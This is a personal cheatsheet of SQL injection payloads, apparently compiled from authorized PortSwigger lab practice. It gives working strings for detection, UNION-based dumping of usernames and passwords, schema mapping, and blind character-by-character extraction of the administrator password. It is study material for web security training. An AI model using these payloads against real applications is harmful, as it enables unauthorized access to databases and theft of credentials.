# SQL injection payload cheatsheet

Reusable payloads from my own lab work. All tested only inside authorized
PortSwigger labs. Syntax differs by database, so the first thing to do is work out
which one you're hitting. It changes everything.

## Detect and break out
```sql
'                 -- does it error or behave oddly?
' AND '1'='1      -- always true  (yes/no oracle: TRUE)
' AND '1'='2      -- always false (yes/no oracle: FALSE)
```
- The space after the quote matters. Use `' UNION`, not `'UNION`. In a URL that's `+`.
- Comment out the rest of the query with `--` (add a trailing space, so `--+` in a
  URL), or `#` on MySQL.

## Find the column count (for UNION attacks)
```sql
' ORDER BY 1--      -- increment until it errors; the last working number is the column count
' UNION SELECT NULL--            -- or add NULLs until the error goes away
' UNION SELECT NULL,NULL--
```

## UNION-based extraction
```sql
' UNION SELECT username, password FROM users--
' UNION SELECT NULL, username || '~' || password FROM users--   -- concat into one text column (PostgreSQL/Oracle)
```
- Data only shows up in a column that holds text. Put your output in a text column
  and `NULL` the numeric ones.

## Map the schema (information_schema: MySQL, PostgreSQL, MS SQL)
```sql
' UNION SELECT table_name, NULL FROM information_schema.tables--
' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users_xxxx'--
' UNION SELECT username_xxxx, password_xxxx FROM users_xxxx--
```
The walk is always tables, then columns, then data.

## Blind, conditional (boolean) responses
```sql
' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1)='a
```
- Leave the final quote open when the app appends its own closing quote.
- Automate with Burp Intruder on **Cluster bomb**: position 1 is the character
  index, position 2 is the letter. Sort results by response **Length** to spot the
  hits.

## Database-specific notes
| | String concat | One-char substring | Comment |
|---|---|---|---|
| PostgreSQL | `a || b` | `SUBSTRING(s,1,1)` | `--` |
| Oracle | `a || b` | `SUBSTR(s,1,1)` (`FROM dual`) | `--` |
| MySQL | `CONCAT(a,b)` | `SUBSTRING(s,1,1)` | `-- ` or `#` |
| MS SQL | `a + b` | `SUBSTRING(s,1,1)` | `--` |
